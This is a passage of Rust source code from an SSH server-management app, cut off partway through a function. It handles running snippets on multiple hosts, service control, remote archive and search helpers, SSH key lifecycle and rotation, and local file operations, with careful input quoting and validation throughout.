//! Higher-level operations built on connections: snippets, stats, services, server-side
//! file helpers, key lifecycle, local files, AI agents, sync, imports and backups.

use std::collections::{BTreeMap, HashMap, HashSet};
use std::path::{Path, PathBuf};
use std::sync::Arc;
use std::time::{Duration, Instant};

use futures::future::join_all;
use serde::{Deserialize, Serialize};
use zeroize::Zeroizing;

use crate::core::{Core, ResolvedHost, resolve_in};
use crate::error::{Error, Result, invalid};
use crate::events::{AgentSession, Event};
use crate::model::*;
use crate::prompts::{AuthPrompt, PromptField};
use crate::texts::{Said, Texts};
use crate::sanitize::{join_remote, parent_remote, perm_string, shell_quote};
use crate::{agents, import, keys, stats, sync, vault};

// ------------------------------------------------------------------ snippets

#[derive(Serialize, Clone, Debug, Default)]
#[serde(rename_all = "camelCase")]
pub struct RunResult {
    pub host_id: Id,
    pub label: String,
    pub exit_code: Option<u32>,
    pub stdout: String,
    pub stderr: String,
    pub duration_ms: u64,
    pub error: Option<String>,
}

/// Replaces `{{name}}` placeholders. Unknown placeholders are an error.
pub fn render_snippet(command: &str, vars: &BTreeMap<String, String>) -> Result<String> {
    let mut out = String::with_capacity(command.len());
    let mut rest = command;
    while let Some(start) = rest.find("{{") {
        out.push_str(&rest[..start]);
        let after = &rest[start + 2..];
        let end = after.find("}}").ok_or_else(|| invalid("A placeholder is missing its closing }}"))?;
        let name = after[..end].trim();
        let v = vars.get(name).ok_or_else(|| invalid(format!("No value for {{{{{name}}}}}")))?;
        out.push_str(v);
        rest = &after[end + 2..];
    }
    out.push_str(rest);
    Ok(out)
}

pub fn snippet_placeholders(command: &str) -> Vec<String> {
    let mut out = Vec::new();
    let mut rest = command;
    while let Some(s) = rest.find("{{") {
        let after = &rest[s + 2..];
        let Some(e) = after.find("}}") else { break };
        let n = after[..e].trim().to_string();
        if !n.is_empty() && !out.contains(&n) {
            out.push(n);
        }
        rest = &after[e + 2..];
    }
    out
}

/// A command as run-on-many sends it: every line break as LF, and none of the characters
/// the UI can't show (the shared list, `unsafe_chars.json`) except tab and newline. The
/// UI's `stripControls` (src/lib/run.ts) removes exactly the same, so the confirmation
/// shows what runs.
fn runnable_command(s: &str) -> String {
    s.replace("\r\n", "\n").replace('\r', "\n").chars().filter(|&c| c == '\t' || c == '\n' || !crate::sanitize::is_unsafe_char(c)).collect()
}

pub async fn run_on_hosts(core: &Arc<Core>, command: &str, vars: &BTreeMap<String, String>, host_ids: &[Id], confirmed: bool) -> Result<Vec<RunResult>> {
    // What runs is what the confirmation showed: no control, invisible or bidi characters
    // (from an imported snippet or a pasted value) that the UI can't show.
    let cmd = runnable_command(&render_snippet(command, vars)?);
    if cmd.trim().is_empty() {
        return Err(invalid("The command is empty"));
    }
    if host_ids.is_empty() {
        return Err(invalid("Pick at least one host"));
    }
    let prod: Vec<String> = core.read(|d| {
        host_ids.iter().filter_map(|id| resolve_in(d, id).ok()).filter(|r| r.environment == Environment::Production).map(|r| r.host.label).collect()
    })?;
    if !prod.is_empty() && !confirmed {
        let (count, hosts) = (prod.len().to_string(), prod.join(", "));
        let ok = crate::prompts::confirm(
            core,
            Said::new("core.run.prod.title", &[], "Run on production?"),
            Said::new("core.run.prod.message", &[("count", &count), ("hosts", &hosts), ("command", &cmd)], format!("This runs on {} production host(s): {}.\n\n{cmd}", prod.len(), hosts)),
            Said::new("core.run.prod.action", &[], "Run it"),
        )
        .await;
        if !ok {
            return Err(Error::Cancelled);
        }
    }
    let futs = host_ids.iter().map(|id| {
        let (core, cmd, id) = (core.clone(), cmd.clone(), id.clone());
        async move {
            let label = core.host(&id).map(|h| h.label).unwrap_or_default();
            let t = Instant::now();
            let r = async {
                let c = core.ssh.get(&core, &id).await?;
                c.exec(&cmd, None, Duration::from_secs(120), 256 * 1024).await
            }
            .await;
            match r {
                Ok(o) => RunResult {
                    host_id: id,
                    label,
                    exit_code: o.code,
                    stdout: o.stdout_str(),
                    stderr: o.stderr_str(),
                    duration_ms: t.elapsed().as_millis() as u64,
                    error: None,
                },
                Err(e) => RunResult { host_id: id, label, duration_ms: t.elapsed().as_millis() as u64, error: Some(e.to_string()), ..Default::default() },
            }
        }
    });
    Ok(join_all(futs).await)
}

// ------------------------------------------------------------------ stats & services

/// Uses the open connection only: polling must never open a connection (or ask for a
/// password) by itself.
pub async fn server_stats(core: &Arc<Core>, host_id: &str) -> Result<stats::ServerStats> {
    let c = core.ssh.existing(host_id).await.ok_or(Error::NotConnected)?;
    let out = c.exec(stats::PROBE, None, Duration::from_secs(20), 512 * 1024).await?;
    let cur = stats::parse(&out.stdout_str(), now_ms())?;
    let mut prev = core.stats_prev.lock().await;
    let s = stats::compute(prev.get(host_id), &cur);
    prev.insert(host_id.to_string(), cur);
    Ok(s)
}

/// A systemd unit name: never starting with '-', so it can't be read as an option.
fn valid_unit(name: &str) -> bool {
    !name.is_empty() && name.len() < 200 && !name.starts_with('-') && name.chars().all(|c| c.is_ascii_alphanumeric() || "@._:-".contains(c))
}

pub async fn service_action(core: &Arc<Core>, host_id: &str, name: &str, action: &str) -> Result<String> {
    if !valid_unit(name) {
        return Err(invalid("Invalid service name"));
    }
    if !matches!(action, "start" | "stop" | "restart" | "reload") {
        return Err(invalid("Invalid action"));
    }
    let c = core.ssh.get(core, host_id).await?;
    // "--": whatever the name is, systemctl reads it as a unit, never as an option.
    let out = crate::sftp::sudo_exec(core, &c, &format!("systemctl {action} -- {}", shell_quote(name))).await?;
    if out.ok() { Ok(out.stdout_str()) } else { Err(Error::Other(out.stderr_str().trim().to_string())) }
}

pub async fn service_logs(core: &Arc<Core>, host_id: &str, name: &str, lines: u32) -> Result<String> {
    if !valid_unit(name) {
        return Err(invalid("Invalid service name"));
    }
    let c = core.ssh.get(core, host_id).await?;
    let out = c.exec_sh(&format!("journalctl -u {} -n {} --no-pager 2>&1", shell_quote(name), lines.min(2000)), None, Duration::from_secs(30), 1 << 20).await?;
    Ok(out.stdout_str())
}

// ------------------------------------------------------------------ server-side file helpers

pub async fn compress(core: &Arc<Core>, host_id: &str, paths: &[String], archive: &str) -> Result<String> {
    if paths.is_empty() {
        return Err(invalid("Nothing to compress"));
    }
    let mut expanded = Vec::with_capacity(paths.len());
    for p in paths {
        expanded.push(crate::sftp::expand(core, host_id, p).await?);
    }
    let paths = &expanded[..];
    let dir = parent_remote(&paths[0]);
    let names: Vec<String> = paths.iter().map(|p| shell_quote(crate::sanitize::file_name_remote(p))).collect();
    let name = if archive.trim().is_empty() { format!("{}.tar.gz", crate::sanitize::file_name_remote(&paths[0])) } else { archive.trim().to_string() };
    if !crate::sanitize::is_safe_component(&name) {
        return Err(invalid("Invalid archive name"));
    }
    let target = join_remote(&dir, &name);
    // `./`: names starting with '-' are never read as options (zip stores them without it)
    let archive_arg = shell_quote(&format!("./{name}"));
    let cmd = if name.ends_with(".zip") {
        let members: Vec<String> = paths.iter().map(|p| shell_quote(&format!("./{}", crate::sanitize::file_name_remote(p)))).collect();
        format!("cd {} && zip -qr {archive_arg} {}", shell_quote(&dir), members.join(" "))
    } else {
        format!("cd {} && tar czf {archive_arg} -- {}", shell_quote(&dir), names.join(" "))
    };
    let c = core.ssh.get(core, host_id).await?;
    let out = c.exec_sh(&cmd, None, Duration::from_secs(3600), 64 * 1024).await?;
    if out.ok() { Ok(target) } else { Err(server_error(&out)) }
}

/// A failed command's stderr for the UI: a few lines, controls and bidi escaped.
fn server_error(out: &crate::ssh::ExecOutput) -> Error {
    let lines: Vec<String> = out.stderr_str().lines().filter(|l| !l.trim().is_empty()).take(4).map(|l| crate::sanitize::display_name(l.trim()).0).collect();
    Error::Other(if lines.is_empty() { "the command failed on the server".into() } else { lines.join("\n") })
}

/// The server script for "Extract here", run in the archive's folder on `./name`.
///
/// Files that already exist are kept: `unzip -n`; `tar --skip-old-files` on GNU tar 1.27
/// and later, `-k` on older GNU tar (RHEL 7's 1.26: existing files then count as
/// errors, but are kept), bsdtar and BusyBox. Member names that are absolute or contain
/// `..` are refused before anything is written. GNU tar, bsdtar and unzip never write
/// through links an archive creates; for other tars, archives with links are refused.
///
/// One line, no backslashes: the login shell quotes it, and csh refuses a newline
/// inside quotes.
fn extract_script(name: &str) -> String {
    let a = shell_quote(&format!("./{name}"));
    if name.to_ascii_lowercase().ends_with(".zip") {
        return format!("exec unzip -q -n {a}");
    }
    format!(
        "if tar tf {a} | grep -Eq '^/|(^|/)[.][.](/|$)'; then echo 'Not extracted: the archive has members outside this folder (absolute or ..)' >&2; exit 3; fi; \
         if tar --version 2>/dev/null | grep -q 'GNU tar'; then \
         if tar --help 2>/dev/null | grep -q -- --skip-old-files; then exec tar xf {a} --skip-old-files --no-same-owner; else exec tar xkf {a} --no-same-owner; fi; \
         elif tar --version 2>/dev/null | grep -q bsdtar; then exec tar xkf {a} --no-same-owner; \
         elif tar tvf {a} | grep -q '^[lh]'; then echo 'Not extracted: the archive has links; extract it in a terminal if you trust it' >&2; exit 3; \
         else exec tar xkf {a}; fi"
    )
}

/// Extracts an archive next to itself. Existing files are kept (see [`extract_script`]).
pub async fn extract(core: &Arc<Core>, host_id: &str, path: &str) -> Result<()> {
    let path = &crate::sftp::expand(core, host_id, path).await?;
    let name = crate::sanitize::file_name_remote(path);
    if crate::sanitize::is_traversal(name) {
        return Err(invalid("Pick an archive"));
    }
    let cmd = format!("cd {} || exit 1; {}", shell_quote(&parent_remote(path)), extract_script(name));
    let c = core.ssh.get(core, host_id).await?;
    let out = c.exec_sh(&cmd, None, Duration::from_secs(3600), 64 * 1024).await?;
    if out.ok() { Ok(()) } else { Err(server_error(&out)) }
}

pub async fn disk_usage(core: &Arc<Core>, host_id: &str, path: &str) -> Result<u64> {
    let path = &crate::sftp::expand(core, host_id, path).await?;
    let c = core.ssh.get(core, host_id).await?;
    let out = c.exec_sh(&format!("du -sk -- {} 2>/dev/null", shell_quote(path)), None, Duration::from_secs(300), 4096).await?;
    out.stdout_str().split_whitespace().next().and_then(|k| k.parse::<u64>().ok()).map(|k| k * 1024).ok_or_else(|| Error::Other("du failed".into()))
}

pub async fn search(core: &Arc<Core>, host_id: &str, dir: &str, pattern: &str) -> Result<Vec<String>> {
    let pat = pattern.trim();
    if pat.is_empty() {
        return Ok(vec![]);
    }
    let dir = &crate::sftp::expand(core, host_id, dir).await?;
    let c = core.ssh.get(core, host_id).await?;
    // a relative folder starting with '-' would be a find expression (`-delete`)
    let cmd = format!("find {} -xdev -iname {} 2>/dev/null | head -n 500", shell_quote(&crate::sftp::dash_safe(dir)), shell_quote(&format!("*{pat}*")));
    let out = c.exec_sh(&cmd, None, Duration::from_secs(60), 1 << 20).await?;
    Ok(out.stdout_str().lines().map(|l| l.to_string()).filter(|l| !l.is_empty()).collect())
}

// ------------------------------------------------------------------ keys

async fn ask_new_passphrase(core: &Arc<Core>, title: Said, allow_empty: bool) -> Result<Option<Zeroizing<String>>> {
    let mut error: Option<Said> = None;
    loop {
        let mut tr = Texts::new().said("title", Some(&title)).with("field.0", "core.field.passphrase", &[]).with("field.1", "core.field.repeatPassphrase", &[]).said("error", error.as_ref());
        if allow_empty {
            tr = tr.with("instructions", "core.key.newPassphrase.emptyOk", &[]);
        }
        let prompt = AuthPrompt {
            prompt_id: String::new(),
            kind: "newPassphrase".into(),
            title: title.text.clone(),
            host: None,
            user: None,
            key_name: None,
            instructions: if allow_empty { "Leave both empty to store the key without a passphrase.".into() } else { String::new() },
            fields: vec![PromptField { label: "Passphrase".into(), echo: false }, PromptField { label: "Repeat passphrase".into(), echo: false }],
            can_remember: false,
            error: error.as_ref().map(|e| e.text.clone()),
            server_message: None,
            tr,
        };
        let Some(ans) = core.prompts.ask_auth(core.sink.as_ref(), prompt).await else { return Err(Error::Cancelled) };
        let a = ans.answers.first().cloned().unwrap_or_default();
        let b = ans.answers.get(1).cloned().unwrap_or_default();
        if *a != *b {
            error = Some(Said::new("core.key.error.passphraseMismatch", &[], "The passphrases don't match"));
            continue;
        }
        if a.is_empty() {
            if allow_empty {
                return Ok(None);
            }
            error = Some(Said::new("core.key.error.enterPassphrase", &[], "Enter a passphrase"));
            continue;
        }
        return Ok(Some(a));
    }
}

pub async fn key_generate(core: &Arc<Core>, name: &str, algorithm: &str, comment: &str, protect: bool) -> Result<KeyRecord> {
    let alg = algorithm.to_string();
    let cm = comment.to_string();
    let key = tokio::task::spawn_blocking(move || keys::generate(&alg, &cm)).await.map_err(|e| Error::Other(e.to_string()))??;
    let pass = if protect { ask_new_passphrase(core, Said::new("core.key.newPassphrase.title", &[("name", name)], format!("Passphrase for “{name}”")), false).await? } else { None };
    // Encrypting with a passphrase runs a slow KDF.
    let (c, name) = (core.clone(), name.to_string());
    tokio::task::spawn_blocking(move || c.key_add(&key, &name, pass.as_deref().map(|s| s.as_str()), None)).await.map_err(|e| Error::Other(e.to_string()))?
}

pub async fn key_import_file(core: &Arc<Core>, path: &str, name: Option<String>) -> Result<KeyRecord> {
    let p = PathBuf::from(path);
    // Bounded on the open file (the size on disk can lie), and wiped after use.
    let bytes = Zeroizing::new(import::read_file_limited(&p, 64 * 1024)?);
    let text = Zeroizing::new(std::str::from_utf8(&bytes).map_err(|_| invalid("That file is not a text key file"))?.to_string());
    let fname = p.file_name().map(|n| n.to_string_lossy().into_owned()).unwrap_or_else(|| "key".into());
    let name = name.filter(|n| !n.trim().is_empty()).unwrap_or(fname.clone());
    if !keys::needs_passphrase(&text) {
        // Decoding can be slow (a big RSA key is validated): off the async workers.
        let t = text.clone();
        let key = tokio::task::spawn_blocking(move || keys::decode(&t, None)).await.map_err(|e| Error::Other(e.to_string()))??;
        return core.key_add(&key, &name, None, Some(path.to_string()));
    }
    let mut error = None;
    for _ in 0..3 {
        let prompt = AuthPrompt {
            prompt_id: String::new(),
            kind: "passphrase".into(),
            title: format!("Passphrase for {fname}"),
            host: None,
            user: None,
            key_name: Some(fname.clone()),
            instructions: "The key is stored in the vault with the same passphrase.".into(),
            fields: vec![PromptField { label: "Passphrase".into(), echo: false }],
            can_remember: false,
            error: error.as_ref().map(|e: &Said| e.text.clone()),
            server_message: None,
            tr: Texts::new()
                .with("title", "core.key.importPassphrase.title", &[("name", &fname)])
                .with("instructions", "core.key.importPassphrase.instructions", &[])
                .with("field.0", "core.field.passphrase", &[])
                .said("error", error.as_ref()),
        };
        let Some(ans) = core.prompts.ask_auth(core.sink.as_ref(), prompt).await else { return Err(Error::Cancelled) };
        let pass = ans.answers.first().cloned().unwrap_or_default();
        // Decoding and re-encoding run the passphrase KDF: keep them off the async workers.
        let (c, t, n, src) = (core.clone(), text.clone(), name.clone(), path.to_string());
        let res = tokio::task::spawn_blocking(move || match keys::decode(&t, Some(&pass)) {
            Ok(key) => Some(c.key_add(&key, &n, Some(&pass), Some(src))),
            Err(_) => None,
        })
        .await
        .map_err(|e| Error::Other(e.to_string()))?;
        match res {
            Some(r) => return r,
            None => error = Some(Said::new("core.key.error.wrongPassphrase", &[], "Wrong passphrase")),
        }
    }
    Err(Error::Auth("wrong passphrase".into()))
}

pub async fn key_change_passphrase(core: &Arc<Core>, id: &str) -> Result<()> {
    let key = crate::ssh::load_key(core, id, true).await?;
    let (rec, _) = core.key_record(id)?;
    let new = ask_new_passphrase(core, Said::new("core.key.changePassphrase.title", &[("name", &rec.name)], format!("New passphrase for “{}”", rec.name)), true).await?;
    let has = new.is_some();
    let pem = tokio::task::spawn_blocking(move || keys::encode_openssh(&key, new.as_deref().map(|s| s.as_str()))).await.map_err(|e| Error::Other(e.to_string()))??;
    core.key_set_material(id, &pem, has)
}

pub fn key_public(core: &Core, id: &str) -> Result<String> {
    Ok(core.key_record(id)?.0.public_key)
}

/// `format`: "openssh" (private, as stored) or "public".
pub fn key_export(core: &Core, id: &str, path: &str, format: &str) -> Result<()> {
    let (rec, pem) = core.key_record(id)?;
    let p = Path::new(path);
    match format {
        "public" => std::fs::write(p, format!("{}\n", rec.public_key))?,
        "openssh" => crate::paths::write_private(p, pem.as_bytes())?,
        _ => return Err(invalid("Unknown export format")),
    }
    Ok(())
}

pub async fn key_install(core: &Arc<Core>, key_id: &str, host_id: &str) -> Result<String> {
    let line = key_public(core, key_id)?;
    let c = core.ssh.get(core, host_id).await?;
    let out = c.exec_sh(&keys::install_command(&line), None, Duration::from_secs(30), 4096).await?;
    if !out.ok() {
        return Err(Error::Other(format!("could not install the key: {}", out.stderr_str().trim())));
    }
    Ok(if out.stdout_str().contains("present") { "present".into() } else { "added".into() })
}

pub async fn key_uninstall(core: &Arc<Core>, key_id: &str, host_id: &str) -> Result<()> {
    uninstall_key(core, key_id, host_id).await.map(|_| ())
}

/// What removing a key from ~/.ssh/authorized_keys found.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
enum Uninstalled {
    Removed,
    /// It wasn't there (the server may take keys from somewhere else).
    Absent,
}

async fn uninstall_key(core: &Arc<Core>, key_id: &str, host_id: &str) -> Result<Uninstalled> {
    let line = key_public(core, key_id)?;
    let c = core.ssh.get(core, host_id).await?;
    let out = c.exec_sh(&keys::remove_command(&line), None, Duration::from_secs(30), 4096).await?;
    if !out.ok() {
        return Err(Error::Other(out.stderr_str().trim().to_string()));
    }
    // The command's last line says which (anything before it comes from shell start-up files).
    match out.stdout_str().lines().rev().map(str::trim).find(|l| !l.is_empty()) {
        Some("removed") => Ok(Uninstalled::Removed),
        Some("absent") => Ok(Uninstalled::Absent),
        _ => Err(Error::Other("the server gave an unexpected answer".into())),
    }
}

/// Removes the old key from an account during a rotation and proves it no longer logs in.
/// Ok only when both hold; otherwise what happened, for the report.
async fn retire_old_key(core: &Arc<Core>, old_id: &str, host_id: &str) -> std::result::Result<(), String> {
    match uninstall_key(core, old_id, host_id).await {
        Ok(Uninstalled::Removed) => {}
        Ok(Uninstalled::Absent) => {
            return Err("the old key wasn't in ~/.ssh/authorized_keys, so nothing was removed; check where this server gets its keys".into());
        }
        Err(e) => return Err(format!("old key not removed: {e}")),
    }
    // The server may also read keys from elsewhere (another AuthorizedKeysFile, an
    // AuthorizedKeysCommand): only a refused login proves the old key is gone.
    match test_login_with_key(core, host_id, old_id).await {
        Err(Error::Auth(_)) => Ok(()),
        Ok(()) => Err("the old key was removed from ~/.ssh/authorized_keys but still logs in: the server also takes keys from somewhere else".into()),
        Err(e) => Err(format!("the old key was removed from ~/.ssh/authorized_keys, but checking that it no longer logs in failed: {e}")),
    }
}

#[derive(Serialize, Clone, Debug, Default)]
#[serde(rename_all = "camelCase")]
pub struct RotateStep {
    pub host_id: Id,
    pub label: String,
    pub installed: bool,
    pub verified: bool,
    pub old_removed: bool,
    pub error: Option<String>,
}

#[derive(Serialize, Clone, Debug, Default)]
#[serde(rename_all = "camelCase")]
pub struct RotateReport {
    pub new_key_id: Id,
    pub steps: Vec<RotateStep>,
}

/// The server account a host entry logs in to: authorized_keys lives there.
fn account_of(r: &ResolvedHost) -> (String, u16, String) {
    (r.host.address.to_lowercase(), r.host.port, r.user.clone())
}

/// Generates a replacement key, installs it everywhere the old one is used, proves it
/// works with a fresh login, points the vault at it, then removes the old key from the
/// servers that no longer need it.
///
/// "Where the old one is used" is resolved like a login is: the host's own key, its
/// identity, or an identity inherited from a folder. A host whose new key didn't verify
/// keeps the old one, and the old key stays on any server account that a host entry still
/// logs in to with it. An identity moves to the new key when all of its hosts verified;
/// otherwise its verified hosts move to a copy of the identity that uses the new key.
pub async fn key_rotate(core: &Arc<Core>, old_id: &str, algorithm: &str, protect: bool) -> Result<RotateReport> {
    let (old, _) = core.key_record(old_id)?;
    let uses_old = |d: &VaultData| -> Vec<ResolvedHost> {
        d.hosts.iter().filter_map(|h| resolve_in(d, &h.id).ok()).filter(|r| r.key_id.as_deref() == Some(old_id)).collect()
    };
    let affected = core.read(uses_old)?;
    let new = key_generate(core, &format!("{} (rotated)", old.name), algorithm, &old.comment, protect).await?;
    let mut report = RotateReport { new_key_id: new.id.clone(), steps: vec![] };
    for r in &affected {
        let h = &r.host;
        let mut step = RotateStep { host_id: h.id.clone(), label: h.label.clone(), ..Default::default() };
        match key_install(core, &new.id, &h.id).await {
            Ok(_) => step.installed = true,
            Err(e) => {
                step.error = Some(e.to_string());
                report.steps.push(step);
                continue;
            }
        }
        match test_login_with_key(core, &h.id, &new.id).await {
            Ok(()) => step.verified = true,
            Err(e) => step.error = Some(format!("the new key did not work: {e}")),
        }
        report.steps.push(step);
    }
    let verified: HashSet<Id> = report.steps.iter().filter(|s| s.verified).map(|s| s.host_id.clone()).collect();

    // Point the vault at the new key.
    core.mutate(|d| {
        let now = now_ms();
        let mut copies: HashMap<String, Id> = HashMap::new();
        for r in affected.iter().filter(|r| verified.contains(&r.host.id)) {
            match r.secret_owner.strip_prefix("identity:") {
                None => {
                    if let Some(h) = d.hosts.iter_mut().find(|h| h.id == r.host.id && h.auth.key_id.as_deref() == Some(old_id)) {
                        h.auth.key_id = Some(new.id.clone());
                        h.updated_at = now;
                    }
                }
                Some(iid) => {
                    let whole = affected.iter().filter(|x| x.secret_owner == r.secret_owner).all(|x| verified.contains(&x.host.id));
                    if whole {
                        if let Some(i) = d.identities.iter_mut().find(|i| i.id == iid && i.key_id.as_deref() == Some(old_id)) {
                            i.key_id = Some(new.id.clone());
                            i.updated_at = now;
                        }
                        continue;
                    }
                    let copy_id = match copies.get(iid) {
                        Some(c) => c.clone(),
                        None => {
                            let Some(orig) = d.identities.iter().find(|i| i.id == iid).cloned() else { continue };
                            let copy = Identity { id: new_id(), name: format!("{} (rotated)", orig.name), key_id: Some(new.id.clone()), updated_at: now, ..orig };
                            if let Some(pw) = d.secrets.get(&format!("identity:{iid}")).cloned() {
                                d.secrets.insert(format!("identity:{}", copy.id), pw);
                            }
                            // The copy's saved password goes where the original's may.
                            if let Some(b) = d.secret_bindings.get(&format!("identity:{iid}")).cloned() {
                                d.secret_bindings.insert(format!("identity:{}", copy.id), b);
                            }
                            copies.insert(iid.to_string(), copy.id.clone());
                            let id = copy.id.clone();
                            d.identities.push(copy);
                            id
                        }
                    };
                    if let Some(h) = d.hosts.iter_mut().find(|h| h.id == r.host.id) {
                        h.auth.identity_id = Some(copy_id);
                        h.updated_at = now;
                    }
                }
            }
        }
        // Identities no host uses move as well.
        for i in d.identities.iter_mut().filter(|i| i.key_id.as_deref() == Some(old_id)) {
            let owner = format!("identity:{}", i.id);
            if !affected.iter().any(|r| r.secret_owner == owner) {
                i.key_id = Some(new.id.clone());
                i.updated_at = now;
            }
        }
        Ok(())
    })?;

    // Remove the old key only from accounts nothing in the vault still logs in to with it.
    let still: HashSet<(String, u16, String)> = core.read(|d| uses_old(d).iter().map(account_of).collect())?;
    let mut removed: HashMap<(String, u16, String), std::result::Result<(), String>> = HashMap::new();
    for step in report.steps.iter_mut().filter(|s| s.verified) {
        let Some(r) = affected.iter().find(|r| r.host.id == step.host_id) else { continue };
        let account = account_of(r);
        if still.contains(&account) {
            step.error = Some("the old key was kept: another host entry still logs in to this account with it".into());
            continue;
        }
        let res = match removed.get(&account) {
            Some(res) => res.clone(),
            None => {
                let res = retire_old_key(core, old_id, &step.host_id).await;
                removed.insert(account, res.clone());
                res
            }
        };
        match res {
            Ok(()) => step.old_removed = true,
            Err(e) => step.error = Some(e),
        }
    }
    Ok(report)
}

/// A fresh (unpooled) login offering only one vault key, as the user the host resolves
/// to (its own, its identity's or a folder default).
pub async fn test_login_with_key(core: &Arc<Core>, host_id: &str, key_id: &str) -> Result<()> {
    let mut r = core.resolve(host_id)?;
    r.key_id = Some(key_id.to_string());
    r.use_agent = false;
    r.use_password = false;
    r.use_keyboard_interactive = false;
    let conn = crate::ssh::connect_resolved(core, &r).await?;
    conn.disconnect().await;
    Ok(())
}

/// Connects once with the given (possibly unsaved) host settings and reports details.
///
/// Saved passwords and unlocked keys are only used when the settings that decide where
/// the login goes are those of the saved record: a typo in an edit, or settings sent by
/// anything else, must not carry them to another server.
pub async fn connection_test(core: &Arc<Core>, host: Host) -> Result<ConnectionDetails> {
    let mut h = host;
    if h.id.is_empty() {
        h.id = format!("test-{}", new_id());
    }
    if h.port == 0 {
        h.port = 22;
    }
    let id = h.id.clone();
    // Resolved against the vault in place (no copy of it): the submitted settings, and the
    // saved record when there is one.
    let (r, stored) = core.read(|d| (crate::core::resolve_host_in(d, h), resolve_in(d, &id).ok()))?;
    let mut r = r?;
    r.use_saved_secrets = stored.is_some_and(|s| same_destination(&s, &r));
    let conn = crate::ssh::connect_resolved(core, &r).await?;
    let mut d = conn.details.lock().unwrap().clone();
    d.latency_ms = conn.latency().await;
    conn.disconnect().await;
    Ok(d)
}

/// Two resolved logins go to the same place with the same credentials: same server
/// account, same jump hosts, same saved-password owner and vault key.
fn same_destination(a: &ResolvedHost, b: &ResolvedHost) -> bool {
    a.secret_target() == b.secret_target() && a.jump_chain == b.jump_chain && a.secret_owner == b.secret_owner && a.key_id == b.key_id
}

pub async fn agent_identities() -> Vec<BTreeMap<String, String>> {
    let Ok(mut agent) = crate::sysagent::client().await else { return vec![] };
    agent
        .request_identities()
        .await
        .unwrap_or_default()
        .into_iter()
        .filter_map(|id| match id {
            russh::keys::agent::AgentIdentity::PublicKey { key, comment } => {
                let mut m = BTreeMap::new();
                m.insert("algorithm".into(), key.algorithm().to_string());
                m.insert("fingerprint".into(), key.fingerprint(russh::keys::HashAlg::Sha256).to_string());
                m.insert("comment".into(), comment);
                Some(m)
            }
            _ => None,
        })
        .collect()
}

// ------------------------------------------------------------------ local files

pub fn local_home() -> String {
    crate::paths::home_dir().display().to_string()
}

pub fn local_list(path: &str) -> Result<DirListing> {
    let p = if path.trim().is_empty() { crate::paths::home_dir() } else { PathBuf::from(path) };
    let p = std::fs::canonicalize(&p).map(|c| crate::paths::plain(&c)).unwrap_or(p);
    let mut entries = Vec::new();
    for e in std::fs::read_dir(&p)? {
        let Ok(e) = e else { continue };
        let name = e.file_name().to_string_lossy().into_owned();
        let Ok(lm) = e.path().symlink_metadata() else { continue };
        let ft = lm.file_type();
        let kind = if ft.is_symlink() {
            "symlink"
        } else if ft.is_dir() {
            "dir"
        } else if ft.is_file() {
            "file"
        } else {
            "other"
        };
        let target = if ft.is_symlink() { std::fs::metadata(e.path()).ok() } else { None };
        #[cfg(unix)]
        let (mode, uid, gid) = {
            use std::os::unix::fs::MetadataExt;
            (lm.mode() & 0o7777, lm.uid(), lm.gid())
        };
        #[cfg(not(unix))]
        let (mode, uid, gid) = (0o644u32, 0u32, 0u32);
        // raw bytes: a name that isn't UTF-8 is flagged and shown as it really is
        let (shown, suspicious) = crate::sanitize::display_raw_name(e.file_name().as_encoded_bytes());
        entries.push(FileEntry {
            name,
            display_name: suspicious.then_some(shown),
            kind: kind.into(),
            size: target.as_ref().map(|m| m.len()).unwrap_or(lm.len()),
            mtime: lm.modified().ok().and_then(|t| t.duration_since(std::time::UNIX_EPOCH).ok()).map(|d| d.as_secs()).unwrap_or(0),
            permissions: mode,
            perm_string: perm_string(mode, kind),
            owner: uid.to_string(),
            group: gid.to_string(),
            link_target: if ft.is_symlink() { std::fs::read_link(e.path()).ok().map(|t| t.display().to_string()) } else { None },
            suspicious_name: suspicious,
            target_is_dir: target.map(|m| m.is_dir()).unwrap_or(false),
        });
    }
    entries.sort_by(|a, b| {
        let ad = a.kind == "dir" || a.target_is_dir;
        let bd = b.kind == "dir" || b.target_is_dir;
        bd.cmp(&ad).then_with(|| a.name.to_lowercase().cmp(&b.name.to_lowercase()))
    });
    Ok(DirListing { path: p.display().to_string(), entries })
}

pub fn local_mkdir(path: &str) -> Result<()> {
    std::fs::create_dir(path)?;
    Ok(())
}

pub fn local_rename(from: &str, to: &str) -> Result<()> {
    if Path::new(to).exists() {
        return Err(invalid("Something with that name already exists"));
    }
    std::fs::rename(from, to)?;
    Ok(())
}

/// Moves to the desktop trash (recoverable). Deletes permanently only when `permanent`
/// is set — the UI asks first when the trash isn't available.
pub fn local_trash(paths: &[String], permanent: bool) -> Result<bool> {
    if !permanent {
        if to_trash(paths) {
            return Ok(true);
        }
        return Err(Error::Other("The trash isn't available here, so nothing was deleted.".into()));
    }
    for p in paths {
        let m = std::fs::symlink_metadata(p)?;
        if m.is_dir() { std::fs::remove_dir_all(p)? } else { std::fs::remove_file(p)? }
    }
    Ok(false)
}

/// Moves to the desktop's trash (gio), on Windows the Recycle Bin. False when these
/// paths have none.
#[cfg(not(windows))]
fn to_trash(paths: &[String]) -> bool {
    std::process::Command::new("gio")
        .arg("trash")
        .arg("--")
        .args(paths)
        .stderr(std::process::Stdio::null())
        .status()
        .map(|s| s.success())
        .unwrap_or(false)
}

#[cfg(windows)]
fn to_trash(paths: &[String]) -> bool {
    crate::win::recycle(paths).inspect_err(|e| log::info!("not moved to the Recycle Bin: {e}")).is_ok()
}

pub fn local_create_file(path: &str) -> Result<()> {
    std::fs::OpenOptions::new().write(true).create_new(true).open(path).map_err(|e| {
        if e.kind() == std::io::ErrorKind::AlreadyExists { invalid("A file with that name already exists") } else { Error::Io(e) }
    })?;
    Ok(())
}

/// Copies files and folders into `dest_dir` (keep-both naming on collisions). Symlinks
/// are copied as links, never followed.
pub fn local_copy(sources: &[String], dest_dir: &str) -> Result<usize> {
    fn copy_tree(src: &Path, dst: &Path, count: &mut usize) -> Result<()> {
        let m = std::fs::symlink_metadata(src)?;
        if m.file_type().is_symlink() {
            #[cfg(unix)]
            std::os::unix::fs::symlink(std::fs::read_link(src)?, dst)?;
        } else if m.is_dir() {
            std::fs::create_dir(dst)?;
            for e in std::fs::read_dir(src)? {
                let e = e?;
                copy_tree(&e.path(), &dst.join(e.file_name()), count)?;
            }
        } else {
            std::fs::copy(src, dst)?;
            *count += 1;
        }
        Ok(())
    }
    let dest = Path::new(dest_dir);
    if !dest.is_dir() {
        return Err(invalid("The destination folder doesn't exist"));
    }
    let mut count = 0;
    for s in sources {
        let src = Path::new(s);
